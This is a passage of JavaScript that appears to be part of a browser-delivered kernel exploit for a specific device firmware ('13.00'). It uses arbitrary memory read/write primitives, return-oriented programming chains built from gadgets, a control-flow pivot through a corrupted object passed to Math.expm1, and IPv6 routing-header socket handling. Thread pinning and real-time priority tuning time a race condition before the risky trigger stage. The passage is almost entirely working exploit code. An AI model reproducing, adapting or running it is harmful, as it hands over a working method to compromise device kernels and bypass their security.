const ga = sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, finalMask.addr).i32;
const gp = sc(SYS.rtprio_thread, RTP_LOOKUP, 0,
finalPrio.addr).i32;
ordinaryRestoreVerified = ra === 0 && rp === 0
&& ga === 0 && gp === 0
&& bytesEqual(finalMask, savedMask, 0x10)
&& bytesEqual(finalPrio, savedPrio, 4);
} catch (_) {}
}
for (let i = 0; i < fds.length; i++) {
try {
if (sc(SYS.setsockopt, fds[i], IP6, RTHDR,
0, 0).i32 === 0) cleanupCleared++;
} catch (_) {}
try {
if (sc(SYS.close, fds[i]).i32 === 0) {
cleanupClosed++; closed[i] = true;
}
} catch (_) {}
}
}
result.cleanup = { total: fds.length,
rthdrCleared: cleanupCleared, closed: cleanupClosed,
schedulingSaved: schedulingSaved,
schedulingTouched: schedulingTouched,
nativeRestoreVerified: schedulingRestored,
ordinaryRestoreVerified: ordinaryRestoreVerified };
result.cleanupVerified = cleanupClosed === fds.length
&& (!schedulingTouched || ordinaryRestoreVerified);
result.powerCycleRequired = !result.cleanupVerified;
result.passed = result.passed && result.cleanupVerified;
if (!result.passed && !result.error)
result.error = result.stage;
return result;
};
const hrtPinnedWorkerPhaseProof = async function (count, core,
leadCalls,
trials) {
const CLOCK_MONOTONIC = 4;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const TARGET_DELTA_NS = 7000;
count = count === undefined
? HRT_PHASE_DEFAULT_RELEASE_COUNT : (count | 0);
core = core === undefined ? 6 : (core | 0);
leadCalls = leadCalls === undefined ? 0 : (leadCalls | 0);
trials = trials === undefined ? 7 : (trials | 0);
if (hrtPinnedPhaseActive || hrtA4TransactionActive
|| hrtPinnedPhaseUnknown)
return { proof: "HRT-PINNED-WORKER-PHASE-SAFE",
passed: false,
stage: hrtPinnedPhaseUnknown
? "prior-worker-task-unknown"
: "already-running",
pageReloadRequired: hrtPinnedPhaseUnknown };
if (hrtDeferredState || hrtDeferredKqs.length)
return { proof: "HRT-PINNED-WORKER-PHASE-SAFE",
passed: false, stage: "deferred-state-present",
powerCycleRequired: true };
if (!workerWired || !rpc || !G.POP_R9_RET)
return { proof: "HRT-PINNED-WORKER-PHASE-SAFE",
passed: false, stage: "worker-or-gadget" };
if (count < 200 || count > 740 || core < 0 || core >= 128
|| leadCalls < 0 || leadCalls > count
|| trials < 1 || trials > 9)
return { proof: "HRT-PINNED-WORKER-PHASE-SAFE",
passed: false, stage: "arguments", count: count,
core: core, leadCalls: leadCalls, trials: trials };
if (!stubAddr.has(SYS.evf_create)
|| !stubAddr.has(SYS.evf_delete)
|| !stubAddr.has(SYS.evf_wait)
|| !stubAddr.has(SYS.evf_set)
|| !stubAddr.has(SYS.evf_clear))
return { proof: "HRT-PINNED-WORKER-PHASE-SAFE",
passed: false, stage: "evf-syscall-stub" };
const postGoCmpTarget = hrtVerifiedMemcmpTarget();
if (!postGoCmpTarget)
return { proof: "HRT-PINNED-WORKER-PHASE-SAFE",
passed: false, stage: "memcmp-signature" };
hrtVerifiedPhase = null;
hrtVerifiedA4DispatchGuard = null;
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const invoke = function (fn) {
try {
const rc = fn() | 0;
return { returned: true, rc: rc,
errno: rc === -1 ? getErrno() : 0 };
} catch (e) {
return { returned: false, rc: -999, errno: -999,
error: (e && e.message)
? e.message : String(e) };
}
};
const bytesEqual = function (a, b, n) {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const bytesHex = function (a, n) {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
};
const readI32 = function (a) {
try { return a.dv.getInt32(0, true); }
catch (_) { return -999; }
};
const readNs = function (a) {
try {
const lo = a.dv.getUint32(0, true) >>> 0;
const hi = a.dv.getInt32(4, true);
const ns = a.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
} catch (_) { return NaN; }
};
const waitTask = async function (task, ms) {
let done = false, value = null;
await Promise.race([
Promise.resolve(task).then(function (v) {
done = true; value = v;
}, function (e) {
done = true; value = { error: String(e) };
}),
new Promise(function (resolve) {
setTimeout(resolve, ms);
})
]);
return { done: done, value: value };
};
const triggerPrepared = function (ctx) {
cellCorrupted = true;
try {
p.write8(mainPivotAddr, ctx.S);
Math.expm1(mainPivotObj);
} finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
const mainSavedMask = alloc(0x10);
const mainOneMask = alloc(0x10);
const mainCheckMask = alloc(0x10);
const mainNativeWorkMask = alloc(0x10);
const mainNativeRestoredMask = alloc(0x10);
const mainSavedPrio = alloc(8), mainWorkPrio = alloc(8);
const mainCheckPrio = alloc(8);
const mainNativeWorkPrio = alloc(8);
const mainNativeRestoredPrio = alloc(8);
const workerSavedMask = alloc(0x10);
const workerOneMask = alloc(0x10);
const workerCheckMask = alloc(0x10);
const workerRestoredMask = alloc(0x10);
const workerSavedPrio = alloc(8);
const workerWorkPrio = alloc(8);
const workerCheckPrio = alloc(8);
const workerRestoredPrio = alloc(8);
const workerReadRc = alloc(8), workerPinRc = alloc(8);
const workerPinCheckRc = alloc(8), workerRestoreRc = alloc(8);
const workerRestoreCheckRc = alloc(8);
const workerReadPrioRc = alloc(8), workerPinPrioRc = alloc(8);
const workerPinPrioCheckRc = alloc(8);
const workerRestorePrioRc = alloc(8);
const workerRestorePrioCheckRc = alloc(8);
const workerReadDone = alloc(8), workerPinDone = alloc(8);
const workerRestoreDone = alloc(8);
const nativeReady = alloc(8), workerDoneWord = alloc(8);
const workerPostGo = alloc(8), postGoZero = alloc(8);
const mainPostGoCmp = alloc(8), finalPostGoCmp = alloc(8);
const evfName = alloc(0x10), evfOutPattern = alloc(8);
const handoffEvfName = alloc(0x10);
const waitRc = alloc(8);
const evfSetRc = alloc(8);
const handoffOutPattern = alloc(8);
const handoffTimeoutUsec = alloc(4);
const handoffWaitRc = alloc(8), handoffSetRc = alloc(8);
const mainT1 = alloc(0x10), mainT2 = alloc(0x10);
const workerTs = alloc(0x10);
const mainClockRc = [alloc(8), alloc(8)];
const workerClockRc = alloc(8), nativeAffRc = alloc(8);
const nativePrioRc = alloc(8), nativeAffCheckRc = alloc(8);
const nativePrioCheckRc = alloc(8);
const mainSetAffRc = alloc(8), mainSetPrioRc = alloc(8);
const mainSetAffCheckRc = alloc(8);
const mainSetPrioCheckRc = alloc(8), sink = alloc(8);
const all = [mainSavedMask, mainOneMask, mainCheckMask,
mainNativeWorkMask, mainNativeRestoredMask,
mainSavedPrio, mainWorkPrio, mainCheckPrio,
mainNativeWorkPrio, mainNativeRestoredPrio,
workerSavedMask, workerOneMask, workerCheckMask,
workerRestoredMask, workerSavedPrio, workerWorkPrio,
workerCheckPrio, workerRestoredPrio,
workerReadRc, workerPinRc, workerPinCheckRc,
workerRestoreRc, workerRestoreCheckRc,
workerReadPrioRc, workerPinPrioRc,
workerPinPrioCheckRc, workerRestorePrioRc,
workerRestorePrioCheckRc,
workerReadDone, workerPinDone, workerRestoreDone,
nativeReady, workerDoneWord, workerPostGo, postGoZero,
mainPostGoCmp, evfName, evfOutPattern,
handoffEvfName,
waitRc, evfSetRc, handoffOutPattern,
handoffTimeoutUsec, handoffWaitRc, handoffSetRc,
mainT1, mainT2, workerTs,
workerClockRc, nativeAffRc, nativePrioRc,
nativeAffCheckRc, nativePrioCheckRc, mainSetAffRc,
mainSetPrioRc, mainSetAffCheckRc,
mainSetPrioCheckRc, sink]
.concat(mainClockRc);
for (let i = 0; i < all.length; i++) all[i].u8.fill(0);
const sentinel = function (a) {
a.dv.setUint32(0, 0x7f7f7f7f, true);
};
[workerReadRc, workerPinRc, workerPinCheckRc,
workerRestoreRc, workerRestoreCheckRc,
workerReadPrioRc, workerPinPrioRc,
workerPinPrioCheckRc, workerRestorePrioRc,
workerRestorePrioCheckRc, waitRc, evfSetRc, mainPostGoCmp,
handoffWaitRc, handoffSetRc, nativeAffRc,
nativePrioRc, nativeAffCheckRc, nativePrioCheckRc,
mainSetAffRc, mainSetPrioRc, mainSetAffCheckRc,
mainSetPrioCheckRc].forEach(sentinel);
handoffTimeoutUsec.dv.setUint32(
0, HRT_EVF_WAIT_TIMEOUT_US, true);
const getAffinity = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return invoke(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const verifyMain = function (mask, prio) {
const ar = getAffinity(mainCheckMask);
const pr = getPriority(mainCheckPrio);
return { affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(mainCheckMask, mask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(mainCheckPrio, prio, 4),
mask: bytesHex(mainCheckMask, 16),
rtprio: bytesHex(mainCheckPrio, 4) };
};
let stage = null, operationError = null;
let mainSavedValid = false, mainSchedulingRestored = false;
let mainRestoreAffinity = null, mainRestorePriority = null;
let mainRestoredReadback = null;
let workerCore = -1, workerSavedValid = false;
let workerTaskDispatched = false, workerTaskKnownDone = false;
let workerPinned = false;
let workerSchedulingRestored = false;
let workerReadResult = null, workerReadTask = null;
let workerTaskResult = null;
let currentSync = null;
let workerReadCtx = null, phaseWorkerCtx = null;
let phaseMainCtx = null;
let evf = -1, handoffEvf = -1;
let evfDeleteResult = null, handoffEvfDeleteResult = null;
const samples = [];
hrtPinnedPhaseActive = true;
hrtA4TransactionActive = true;
try {
const ma = getAffinity(mainSavedMask);
const mp = getPriority(mainSavedPrio);
mainSavedValid = ma.rc === 0 && mp.rc === 0;
if (!mainSavedValid) {
stage = "save-main-scheduling";
throw new Error(stage);
}
const coreAllowed = !!(mainSavedMask.u8[(core / 8) | 0]
& (1 << (core & 7)));
if (!coreAllowed) {
stage = "main-core-not-allowed";
throw new Error(stage);
}
mainOneMask.u8[(core / 8) | 0] = 1 << (core & 7);
mainWorkPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
mainWorkPrio.dv.setUint16(2, RTP, true);
workerWorkPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
workerWorkPrio.dv.setUint16(2, HRT_WORKER_RTP, true);
workerReadCtx = makeCtx("hrt-phase-worker-aff-read", 0x4000);
if (!workerReadCtx) throw new Error("worker-read-context");
let rb = chain(workerReadCtx)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, workerSavedMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(workerReadRc.addr)
.args([RTP_LOOKUP, 0, workerSavedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerReadPrioRc.addr)
.store(workerReadDone.addr, 1).end();
layout(workerReadCtx, rb.insts, rb.targetIdx);
workerReadTask = rpc("fire", workerReadCtx.S.low,
workerReadCtx.S.hi);
workerReadResult = await waitTask(workerReadTask, 1000);
if (!workerReadResult.done)
workerReadResult = await waitTask(workerReadTask, 2200);
if (!workerReadResult.done) {
hrtPinnedPhaseUnknown = true;
stage = "worker-scheduling-read-unknown";
throw new Error(stage);
}
workerSavedValid = workerReadResult.done
&& (p.read4(workerReadDone.addr) >>> 0) === 1
&& readI32(workerReadRc) === 0
&& readI32(workerReadPrioRc) === 0;
if (!workerSavedValid) {
stage = "read-worker-affinity";
throw new Error(stage);
}
workerCore = core;
if (!(workerSavedMask.u8[(core / 8) | 0]
& (1 << (core & 7)))) {
stage = "worker-core-not-allowed";
throw new Error(stage);
}
workerOneMask.u8[(workerCore / 8) | 0]
= 1 << (workerCore & 7);
phaseWorkerCtx = makeCtx("hrt-phase-worker", 0x4000);
phaseMainCtx = makeCtx("hrt-phase-main", 0x10000);
if (!phaseWorkerCtx || !phaseMainCtx)
throw new Error("phase-context");
evf = sc(SYS.evf_create, evfName.addr, 0, 0).i32;
if (evf < 0) {
stage = "evf-create";
throw new Error(stage);
}
handoffEvf = sc(SYS.evf_create,
handoffEvfName.addr, 0, 0).i32;
if (handoffEvf < 0) {
stage = "handoff-evf-create";
throw new Error(stage);
}
const waitGate = { id: evf,
outPattern: evfOutPattern,
timeoutUsec: null,
rc: waitRc, setRc: evfSetRc };
const handoffGate = { id: handoffEvf,
outPattern: handoffOutPattern,
timeoutUsec: handoffTimeoutUsec,
rc: handoffWaitRc, setRc: handoffSetRc };
const workerEnterRc = {
setAffinity: workerPinRc,
setPriority: workerPinPrioRc,
checkAffinity: workerPinCheckRc,
checkPriority: workerPinPrioCheckRc
};
const workerLeaveRc = {
restoreAffinity: workerRestoreRc,
restorePriority: workerRestorePrioRc,
checkAffinity: workerRestoreCheckRc,
checkPriority: workerRestorePrioCheckRc
};
const mainLeaveRc = {
restoreAffinity: nativeAffRc,
restorePriority: nativePrioRc,
checkAffinity: nativeAffCheckRc,
checkPriority: nativePrioCheckRc
};
let wb = appendHrtWorkerNativePrefix(
chain(phaseWorkerCtx), CURRENT_TID, workerOneMask,
workerWorkPrio, workerEnterRc, workerCheckMask,
workerCheckPrio, workerPinDone, nativeReady,
waitGate, sink)
.store(workerPostGo.addr, 1)
.rawRepeat(G.POP_RAX_RET.add32(1), 1)
.args([CLOCK_MONOTONIC, workerTs.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(workerClockRc.addr)
.args([handoffGate.id, 1])
.call(stubAddr.get(SYS.evf_set))
.saveRax(handoffGate.setRc.addr);
wb = appendHrtNativeScheduleLeave(wb, CURRENT_TID,
workerSavedMask, workerSavedPrio, workerLeaveRc,
workerRestoredMask, workerRestoredPrio)
.store(workerRestoreDone.addr, 1)
.store(workerDoneWord.addr, 1);
const wd = wb.end();
layout(phaseWorkerCtx, wd.insts, wd.targetIdx);
let mb = chain(phaseMainCtx)
.args([CLOCK_MONOTONIC, mainT1.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(mainClockRc[0].addr);
mb = appendHrtPacingAndRelease(mb, count, leadCalls,
waitGate, sink);
mb = mb.args([CLOCK_MONOTONIC, mainT2.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(mainClockRc[1].addr)
.args([workerPostGo.addr, postGoZero.addr, 8])
.call(postGoCmpTarget)
.saveRax(mainPostGoCmp.addr)
.args([handoffGate.id, 1, HRT_EVF_WAIT_FLAGS,
handoffGate.outPattern.addr,
handoffGate.timeoutUsec.addr])
.call(stubAddr.get(SYS.evf_wait))
.saveRax(handoffGate.rc.addr);
mb = appendHrtNativeScheduleLeave(mb, CURRENT_TID,
mainSavedMask, mainSavedPrio, mainLeaveRc,
mainNativeRestoredMask, mainNativeRestoredPrio);
const md = mb.end();
layout(phaseMainCtx, md.insts, md.targetIdx);
for (let trial = 0; trial < trials; trial++) {
if (trial > 0 && (currentSync !== null
|| !workerTaskKnownDone
|| !workerSchedulingRestored
|| !mainSchedulingRestored)) {
stage = "prior-trial-incomplete-" + trial;
throw new Error(stage);
}
workerTaskKnownDone = false;
workerSchedulingRestored = false;
workerPinned = false;
mainSchedulingRestored = false;
layout(phaseWorkerCtx, wd.insts, wd.targetIdx);
layout(phaseMainCtx, md.insts, md.targetIdx);
handoffTimeoutUsec.dv.setUint32(
0, HRT_EVF_WAIT_TIMEOUT_US, true);
nativeReady.u8.fill(0);
workerPostGo.u8.fill(0); postGoZero.u8.fill(0);
workerDoneWord.u8.fill(0); mainT1.u8.fill(0);
mainT2.u8.fill(0); workerTs.u8.fill(0);
workerPinDone.u8.fill(0);
workerRestoreDone.u8.fill(0);
workerCheckMask.u8.fill(0);
workerCheckPrio.u8.fill(0);
workerRestoredMask.u8.fill(0);
workerRestoredPrio.u8.fill(0);
mainNativeWorkMask.u8.fill(0);
mainNativeWorkPrio.u8.fill(0);
mainNativeRestoredMask.u8.fill(0);
mainNativeRestoredPrio.u8.fill(0);
evfOutPattern.u8.fill(0);
handoffOutPattern.u8.fill(0);
mainClockRc.forEach(sentinel); sentinel(workerClockRc);
[waitRc, evfSetRc, handoffWaitRc, handoffSetRc,
mainPostGoCmp,
nativeAffRc, nativePrioRc,
nativeAffCheckRc, nativePrioCheckRc,
mainSetAffRc, mainSetPrioRc,
mainSetAffCheckRc, mainSetPrioCheckRc,
workerPinRc, workerPinPrioRc,
workerPinCheckRc, workerPinPrioCheckRc,
workerRestoreRc, workerRestorePrioRc,
workerRestoreCheckRc,
workerRestorePrioCheckRc].forEach(sentinel);
const clearRc = sc(SYS.evf_clear, evf, 0).i32;
if (clearRc !== 0) {
stage = "evf-clear";
throw new Error(stage);
}
const handoffClearRc = sc(
SYS.evf_clear, handoffEvf, 0).i32;
if (handoffClearRc !== 0) {
stage = "handoff-evf-clear";
throw new Error(stage);
}
currentSync = rpc("fire", phaseWorkerCtx.S.low,
phaseWorkerCtx.S.hi);
workerTaskDispatched = true;
const readyDeadline = Date.now()
+ HRT_WORKER_READY_TIMEOUT_MS;
while (Date.now() < readyDeadline
&& (p.read4(nativeReady.addr) >>> 0) !== 1) {}
workerPinned = (p.read4(nativeReady.addr) >>> 0) === 1
&& (p.read4(workerPinDone.addr) >>> 0) === 1
&& readI32(workerPinRc) === 0
&& readI32(workerPinPrioRc) === 0
&& readI32(workerPinCheckRc) === 0
&& readI32(workerPinPrioCheckRc) === 0
&& bytesEqual(workerCheckMask,
workerOneMask, 16)
&& bytesEqual(workerCheckPrio,
workerWorkPrio, 4);
if (!workerPinned) {
stage = "worker-native-not-ready";
throw new Error(stage);
}
if (readI32(waitRc) !== 0x7f7f7f7f
|| (p.read4(workerDoneWord.addr) >>> 0) !== 0) {
stage = "worker-event-wait-ended-before-trigger";
throw new Error(stage);
}
const msa = setAffinity(mainOneMask);
mainSetAffRc.dv.setInt32(0, msa.rc, true);
if (!msa.returned || msa.rc !== 0) {
stage = "main-preflight-set-affinity";
throw new Error(stage);
}
const msp = setPriority(mainWorkPrio);
mainSetPrioRc.dv.setInt32(0, msp.rc, true);
if (!msp.returned || msp.rc !== 0) {
stage = "main-preflight-set-priority";
throw new Error(stage);
}
const mca = getAffinity(mainNativeWorkMask);
mainSetAffCheckRc.dv.setInt32(0, mca.rc, true);
const mcp = getPriority(mainNativeWorkPrio);
mainSetPrioCheckRc.dv.setInt32(0, mcp.rc, true);
if (!mca.returned || mca.rc !== 0
|| !mcp.returned || mcp.rc !== 0
|| !bytesEqual(mainNativeWorkMask,
mainOneMask, 16)
|| !bytesEqual(mainNativeWorkPrio,
mainWorkPrio, 4)) {
stage = "main-preflight-readback";
throw new Error(stage);
}
triggerPrepared(phaseMainCtx);
let wr = await waitTask(currentSync, 1000);
if (!wr.done) wr = await waitTask(currentSync, 2200);
workerTaskResult = wr;
const workerDone = wr.done && wr.value === true
&& (p.read4(workerDoneWord.addr) >>> 0) === 1;
workerTaskKnownDone = workerDone;
workerSchedulingRestored = workerDone
&& (p.read4(workerRestoreDone.addr) >>> 0) === 1
&& readI32(workerRestoreRc) === 0
&& readI32(workerRestorePrioRc) === 0
&& readI32(workerRestoreCheckRc) === 0
&& readI32(workerRestorePrioCheckRc) === 0
&& bytesEqual(workerRestoredMask,
workerSavedMask, 16)
&& bytesEqual(workerRestoredPrio,
workerSavedPrio, 4);
if (!workerDone || !workerSchedulingRestored
|| readI32(waitRc) !== 0
|| evfOutPattern.dv.getUint32(0, true) !== 1
|| readI32(evfSetRc) !== 0
|| readI32(handoffWaitRc) !== 0
|| handoffOutPattern.dv.getUint32(0, true) !== 1
|| readI32(handoffSetRc) !== 0
|| readI32(mainPostGoCmp) !== 0
|| (p.read4(workerPostGo.addr) >>> 0) !== 1
|| readI32(workerClockRc) !== 0
|| readI32(mainClockRc[0]) !== 0
|| readI32(mainClockRc[1]) !== 0) {
stage = "phase-chain-result";
throw new Error(stage);
}
currentSync = null;
mainRestoredReadback = verifyMain(mainSavedMask,
mainSavedPrio);
const mainEntered = readI32(mainSetAffRc) === 0
&& readI32(mainSetPrioRc) === 0
&& readI32(mainSetAffCheckRc) === 0
&& readI32(mainSetPrioCheckRc) === 0
&& bytesEqual(mainNativeWorkMask,
mainOneMask, 16)
&& bytesEqual(mainNativeWorkPrio,
mainWorkPrio, 4);
mainSchedulingRestored = mainEntered
&& readI32(nativeAffRc) === 0
&& readI32(nativePrioRc) === 0
&& readI32(nativeAffCheckRc) === 0
&& readI32(nativePrioCheckRc) === 0
&& bytesEqual(mainNativeRestoredMask,
mainSavedMask, 16)
&& bytesEqual(mainNativeRestoredPrio,
mainSavedPrio, 4)
&& mainRestoredReadback.affinityMatches
&& mainRestoredReadback.priorityMatches;
if (!mainSchedulingRestored) {
stage = "native-main-restore";
throw new Error(stage);
}
const a = readNs(mainT1), z = readNs(mainT2);
const w = readNs(workerTs);
if (![a, z, w].every(Number.isFinite) || z < a) {
stage = "timestamps";
throw new Error(stage);
}
samples.push({ trial: trial,
paceNs: z - a,
nsPerMainCall: Math.round((z - a) / count),
workerPreKillFromMainT2Ns: w - z });
}
} catch (e) {
operationError = (e && e.message) ? e.message : String(e);
if (!stage) stage = "exception: " + operationError;
} finally {
if (mainSavedValid) {
mainRestoreAffinity = setAffinity(mainSavedMask);
mainRestorePriority = setPriority(mainSavedPrio);
mainRestoredReadback = verifyMain(mainSavedMask,
mainSavedPrio);
mainSchedulingRestored = mainRestoreAffinity.rc === 0
&& mainRestorePriority.rc === 0
&& mainRestoredReadback.affinityMatches
&& mainRestoredReadback.priorityMatches;
}
if (currentSync) {
if (evf >= 0) {
try { sc(SYS.evf_set, evf, 1); } catch (_) {}
}
workerTaskResult = await waitTask(currentSync, 2200);
workerTaskKnownDone = workerTaskResult.done
&& workerTaskResult.value === true
&& (p.read4(workerDoneWord.addr) >>> 0) === 1;
workerSchedulingRestored = workerTaskKnownDone
&& (p.read4(workerRestoreDone.addr) >>> 0) === 1
&& readI32(workerRestoreRc) === 0
&& readI32(workerRestorePrioRc) === 0
&& readI32(workerRestoreCheckRc) === 0
&& readI32(workerRestorePrioCheckRc) === 0
&& bytesEqual(workerRestoredMask,
workerSavedMask, 16)
&& bytesEqual(workerRestoredPrio,
workerSavedPrio, 4);
}
if (!workerTaskDispatched) {
workerSchedulingRestored = true;
}
if (evf >= 0 && (!workerTaskDispatched
|| workerTaskKnownDone)) {
evfDeleteResult = invoke(function () {
return sc(SYS.evf_delete, evf).i32;
});
if (evfDeleteResult.rc === 0) evf = -1;
}
if (handoffEvf >= 0 && (!workerTaskDispatched
|| workerTaskKnownDone)) {
handoffEvfDeleteResult = invoke(function () {
return sc(SYS.evf_delete, handoffEvf).i32;
});
if (handoffEvfDeleteResult.rc === 0) handoffEvf = -1;
}
if (evf >= 0 || handoffEvf >= 0)
hrtPinnedPhaseUnknown = true;
if (workerTaskDispatched
&& (!workerTaskKnownDone
|| !workerSchedulingRestored))
hrtPinnedPhaseUnknown = true;
if (mainSavedValid && !mainSchedulingRestored)
hrtPinnedPhaseUnknown = true;
hrtPinnedPhaseActive = false;
hrtA4TransactionActive = false;
}
const deltas = samples.map(function (v) {
return v.workerPreKillFromMainT2Ns;
}).sort(function (a, b) { return a - b; });
const paces = samples.map(function (v) {
return v.paceNs;
}).sort(function (a, b) { return a - b; });
const perCalls = samples.map(function (v) {
return v.nsPerMainCall;
}).sort(function (a, b) { return a - b; });
const medianDelta = deltas.length
? deltas[(deltas.length / 2) | 0] : null;
const medianPerCall = perCalls.length
? perCalls[(perCalls.length / 2) | 0] : null;
const recommendedLeadCalls = 0;
const complete = samples.length === trials;
const releaseMaxNs = complete
? paces[paces.length - 1] : null;
const paceSpreadNs = complete
? paces[paces.length - 1] - paces[0] : null;
const minReleaseReserveNs = complete
? HRT_PHASE_RELEASE_LOWER_NS - releaseMaxNs : null;
const releaseBeforeLower = complete
&& trials === HRT_PHASE_REQUIRED_TRIALS
&& releaseMaxNs <= HRT_PHASE_RELEASE_MAX_NS
&& paceSpreadNs <= HRT_PHASE_RELEASE_MAX_SPREAD_NS
&& minReleaseReserveNs >= HRT_PHASE_RELEASE_LOWER_NS
- HRT_PHASE_RELEASE_MAX_NS;
const phaseInGate = releaseBeforeLower
&& leadCalls === 0 && workerCore === core
&& deltas[0] >= 3000
&& deltas[deltas.length - 1] <= 12000
&& deltas[deltas.length - 1] - deltas[0] <= 6000;
const measurementPassed = complete && workerPinned
&& workerTaskKnownDone && mainSchedulingRestored
&& workerSchedulingRestored && evf < 0 && handoffEvf < 0
&& !!evfDeleteResult && evfDeleteResult.rc === 0
&& !!handoffEvfDeleteResult
&& handoffEvfDeleteResult.rc === 0
&& !hrtPinnedPhaseUnknown;
const readyForRisk = measurementPassed && phaseInGate;
if (readyForRisk)
hrtVerifiedPhase = {
firmware: key,
schedulePlanVersion: HRT_SCHEDULE_PLAN_VERSION,
rendezvous: "same-core-fifo-two-evf-handoff",
count: count, core: core, workerCore: workerCore,
leadCalls: leadCalls,
workerDelayCalls: HRT_WORKER_DELAY_CALLS,
sameCoreHandoff: true,
handoffWaitValidated: true,
postGoValidated: true,
mainFifo: true, workerFifo: true,
mainEntryMode: "js-preflight-readback",
mainRtp: RTP, workerRtp: HRT_WORKER_RTP,
trials: trials,
minDeltaNs: deltas[0],
maxDeltaNs: deltas[deltas.length - 1],
minPaceNs: paces[0],
maxPaceNs: paces[paces.length - 1],
releaseBeforeLower: releaseBeforeLower,
releaseMaxNs: releaseMaxNs,
paceSpreadNs: paceSpreadNs,
minReleaseReserveNs: minReleaseReserveNs,
verifiedAtMs: Date.now()
};
return {
proof: "HRT-PINNED-WORKER-PHASE-SAFE", firmware: key,
destructiveWorkAttempted: false, noHrtObject: true,
noSignal: true, passed: measurementPassed,
readyForRisk: readyForRisk,
stage: stage || (measurementPassed && !phaseInGate
? "early-release-or-phase-out-of-gate" : null),
operationError: operationError, count: count, core: core,
workerCore: workerCore, leadCalls: leadCalls,
schedulePlanVersion: HRT_SCHEDULE_PLAN_VERSION,
rendezvous: "same-core-fifo-two-evf-handoff",
mainEntryMode: "js-preflight-readback",
workerDelayCalls: HRT_WORKER_DELAY_CALLS, trials: trials,
workerEventWaitTimeoutUs: null,
workerReadyTimeoutMs: HRT_WORKER_READY_TIMEOUT_MS,
samples: samples, medianDeltaNs: medianDelta,
minDeltaNs: deltas.length ? deltas[0] : null,
maxDeltaNs: deltas.length
? deltas[deltas.length - 1] : null,
minPaceNs: paces.length ? paces[0] : null,
maxPaceNs: paces.length
? paces[paces.length - 1] : null,
releaseBeforeLower: releaseBeforeLower,
releaseMaxNs: releaseMaxNs,
paceSpreadNs: paceSpreadNs,
minReleaseReserveNs: minReleaseReserveNs,
releasePolicy: { requiredTrials: HRT_PHASE_REQUIRED_TRIALS,
intendedCount: HRT_PHASE_DEFAULT_RELEASE_COUNT,
absoluteLowerNs: HRT_PHASE_RELEASE_LOWER_NS,
maximumReleaseNs: HRT_PHASE_RELEASE_MAX_NS,
maximumSpreadNs:
HRT_PHASE_RELEASE_MAX_SPREAD_NS },
medianNsPerMainCall: medianPerCall,
targetDeltaNs: TARGET_DELTA_NS,
phaseInGate: phaseInGate,
recommendedLeadCalls: recommendedLeadCalls,
workerAffinity: {
savedMask: bytesHex(workerSavedMask, 16),
targetMask: bytesHex(workerOneMask, 16),
restoredMask: bytesHex(workerRestoredMask, 16),
savedRtprio: bytesHex(workerSavedPrio, 4),
targetRtprio: bytesHex(workerWorkPrio, 4),
restoredRtprio: bytesHex(workerRestoredPrio, 4),
read: workerReadResult,
nativeTask: workerTaskResult,
nativeReady: p.read4(nativeReady.addr) >>> 0,
eventWaitRc: readI32(waitRc),
eventPattern: evfOutPattern.dv.getUint32(0, true),
pinned: workerPinned,
restored: workerSchedulingRestored
},
eventFlag: { deleted: evf < 0 && handoffEvf < 0,
startDelete: evfDeleteResult,
handoffDelete: handoffEvfDeleteResult,
handoffWaitRc: readI32(handoffWaitRc),
handoffPattern:
handoffOutPattern.dv.getUint32(0, true),
handoffSetRc: readI32(handoffSetRc) },
postGo: {
mainCompareRc: readI32(mainPostGoCmp),
mainObservedZero: readI32(mainPostGoCmp) === 0,
workerMarker: p.read4(workerPostGo.addr) >>> 0
},
mainSchedulingRestored: mainSchedulingRestored,
mainRestoredReadback: mainRestoredReadback,
pageReloadRequired: hrtPinnedPhaseUnknown,
powerCycleRequired: false
};
};
let hrtWorkerPausePathActive = false;
let hrtWorkerPauseUnknown = false;
const hrtWorkerPausePathProof = async function (count) {
const PROOF = "HRT-WORKER-PAUSE-PATH-SAFE";
const MAX_COUNT = 30000;
count = count === undefined ? 0 : (count | 0);
if (key !== "13.00")
return { proof: PROOF, passed: false,
stage: "fw13.00-only", firmware: key };
if (count < 0 || count > MAX_COUNT)
return { proof: PROOF, passed: false,
stage: "arguments", count: count,
maxCount: MAX_COUNT };
if (hrtWorkerPausePathActive || hrtWorkerPauseUnknown
|| hrtPinnedPhaseActive || hrtA4TransactionActive)
return { proof: PROOF, passed: false,
stage: hrtWorkerPauseUnknown
? "prior-worker-task-unknown"
: "already-running",
pageReloadRequired: hrtWorkerPauseUnknown };
if (!workerWired || !rpc)
return { proof: PROOF, passed: false,
stage: "worker-not-wired" };
